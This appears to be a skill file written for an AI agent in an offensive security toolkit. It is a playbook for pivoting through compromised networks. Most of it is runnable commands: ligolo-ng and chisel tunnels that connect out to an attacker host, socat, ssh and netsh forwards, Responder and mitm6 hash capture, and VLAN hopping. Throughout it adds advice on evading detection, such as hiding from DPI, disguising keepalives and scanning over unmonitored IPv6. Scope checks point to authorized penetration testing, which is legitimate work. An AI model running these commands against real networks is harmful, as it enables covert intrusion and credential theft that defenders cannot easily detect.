---
name: s3x-network-pivot-tunnel
description: Move through a network without a trail — multi-homed discovery, port forwarding, SOCKS and TUN tunnels (ligolo-ng, chisel, socat, ssh), protocol tunneling, LLMNR/NBT-NS, IPv6, VLAN, route management both ways, teardown. Use when a foothold has a second NIC or route in scope. Skip single-homed hosts.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [pivoting, tunneling, ligolo, chisel, socks, vlan, llmnr, ipv6, network]
---

# 🕳️ Pivoting & Tunneling

> A tunnel is an artifact, a route and a single point of failure. Build the
> smallest one that reaches the objective, and know how it dies.

## When to use

- A foothold host has a second NIC, a second route, or an internal-only reachable
  subnet in scope.

## Preconditions

- A foothold host with a second NIC or route, in scope.
- The new subnet confirmed against the scope file.
- Local admin/root or the ability to bind a TUN device or port.
- Client-side tooling (`proxychains`, route management) prepared.

## Phase 0 — Map before you tunnel

```bash
# interfaces, routes, neighbours, listeners
ip -br a; ip r; cat /etc/resolv.conf
ip neigh | awk '{print $1,$5}'
ss -tulpn
# what this host can reach that our egress cannot
for h in $(ip neigh | awk '{print $1}' | head -20); do timeout 1 bash -c "</dev/tcp/$h/445" 2>/dev/null && echo "$h:445 open"; done
```

On Windows: `ipconfig /all`, `route print`, `arp -a`, `netstat -ano`.
Record the subnets, then confirm which are in scope — a second NIC frequently
points at a *management* network that is out of scope.

## Phase 1 — Choose the mechanism

| Need | Mechanism | Footprint |
|------|-----------|-----------|
| One port, one host | `socat` / `ssh -L` | 1 listener |
| Full TCP/UDP, many hosts | `ligolo-ng` (TUN) | 1 listener + tun iface |
| Web-only egress | `chisel` over WebSocket | HTTP noise |
| DNS-only egress | `iodine` / `dnscat2` | resolver logs |
| ICMP-only egress | `ptunnel-ng` | pcap-detectable |
| Windows without tooling | `netsh interface portproxy` | config change on host |
| Reusable proxy | SOCKS5 (`chisel -reverse`, `ssh -D`) | needs `proxychains` client-side |

**Prefer TUN-based (`ligolo-ng`)**: it gives real routes, real UDP, real ICMP, and
scanning tools work unmodified. Prefer `chisel` when only 443 works.

## Phase 2 — ligolo-ng (recommended)

```bash
# attack host
./proxy -selfcert -laddr 0.0.0.0:11601
# target (agent)
./agent -connect <attack>:11601 -ignore-cert
# in the proxy session
session           # select the agent
ifconfig          # list interfaces on the target
ifconfig --name eth1
start             # tunnel up
# attack host, separate shell
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 10.10.10.0/24 dev ligolo
```

Remember: the *target* initiates outbound, so no inbound listener is needed on the
target. `--tun` names and `autoroute` exist too; verify the route table after.

## Phase 3 — chisel (web egress)

```bash
# server side (attack host)
./chisel server -p 8443 --reverse --tls-domain cdn.example   # cover with a real cert
# target side: reverse SOCKS
./chisel client https://attack:8443 R:socks
# then locally
proxychains4 -q nxc smb 10.10.10.0/24 -u user -p pass
```

Over `:443` with a real certificate and a plausible `Host` this is nearly
invisible to DPI. Chisel's default UA is a tell — set `--fingerprint` or front it
with nginx.

## Phase 4 — Minimal port forwards

```bash
# local forward via an existing ssh
ssh -N -L 127.0.0.1:13389:10.10.10.20:3389 user@jump
# socat on a compromised host, one port
socat TCP-LISTEN:8080,fork,reuseaddr TCP:10.10.10.20:80
# Windows, no tooling
netsh interface portproxy add v4tov4 listenport=8080 connectaddress=10.10.10.20 connectport=80
# UDP through an ssh tunnel needs a relay (socat UDP4-LISTEN ... UDP4:...)
```

## Phase 5 — Name resolution poisoning on a flat segment

```bash
# LLMNR / NBT-NS / mDNS responder — captures hashes passively
sudo responder -I eth0 -A
# WPAD via rogue DHCP/DNS with a real answer
sudo responder -I eth0 -wv
```
`-A` (analyze) mode only logs, `-w` starts the WPAD proxy. On a Windows segment this
is ~1 broadcast per user action — very quiet, very productive.

## Phase 6 — VLAN and L2

- **DTP**: `dtp-spoof`/`yersinia dtp` — negotiate a trunk, see all VLANs.
- **CDP/LLDP**: `cdp-spoof` reveals neighbour topology instantly.
- **802.1Q double tagging**: if native VLAN is attacker-reachable, tagged frames
  for another VLAN may leak one-way (`yersinia`/scapy).
- **ARP spoof** is loud (gratuitous ARP storm) — prefer passive first.

## Phase 7 — IPv6

IPv6 is usually unmonitored and often unfiltered:

```bash
# SLAAC/RA presence
sudo rdisc6 eth0
# if the segment is v6-enabled, prefer it for scanning (no NetFlow coverage)
nmap -6 -sn fe80::/10 --discovery-ignore-routers
```
`mitm6` for WPAD-over-DHCPv6 against Windows is the highest-yield v6 technique.

## Phase 8 — Tunnel discipline

| Rule | Reason |
|------|--------|
| One tunnel per objective path | simpler teardown, smaller blast radius |
| Name the tunnel device/port with the engagement token | deconfliction |
| Never scan a whole /16 through a SOCKS proxy | it will time out for days |
| Keep a keepalive but make it look like app traffic | dead tunnels are silent failures |
| Log the tunnel start/stop with UTC times | the report needs it |
| Kill the tunnel *after* the evidence copy, not before | you lose access on teardown |

## Telemetry map

| Action | Source | Notes |
|--------|--------|-------|
| ligolo agent check-in | outbound TLS to 11601, beacon every 3 s | constant small flows |
| chisel | HTTP/WebSocket upgrade | inspectable if TLS-terminated |
| `netsh portproxy` | registry change, `netsh` in 4688 | persists |
| Responder | LLMNR/NBT-NS answers | broadcast-visible on segment |
| DHCPv6 spoof | RA/DHCPv6 traffic | only on v6 segments |
| Tunnelled scans | flows from the *target's* IP | target's IP gets the reputation |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| Route exists but nothing answers | target egress blocked, tunnel up but dead | check the agent log first |
| Tools hang on the proxy | SOCKS can't do UDP/ICMP | switch to TUN (`ligolo`) |
| `ip route add` fails | TUN iface owned by another user | recreate with `user $(whoami)` |
| Port forward works, RDP fails | TLS/cert pinning to the real name | add a hosts entry, use the FQDN |
| Tunnel dies every ~60 s | proxy/NAT idle timeout | keepalive at 30 s |

## Checklist

- [ ] Second-NIC subnets identified and scope-checked
- [ ] Mechanism chosen deliberately (TUN preferred)
- [ ] Tunnel token-named, start/stop times logged
- [ ] Client-side route/proxychains configured and recorded
- [ ] L2/L3 naming poisoning run only if scope allows
- [ ] IPv6 path checked before assuming v4-only
- [ ] Teardown commands written *before* teardown is needed
- [ ] Evidence copied before the tunnel is closed

## Handoff

→ `s3x-active-directory-assault` (reached DC), `s3x-network-service-exploitation` (service sweep),
`s3x-covert-exfil` (data over the tunnel), `s3x-report-deliverable`.
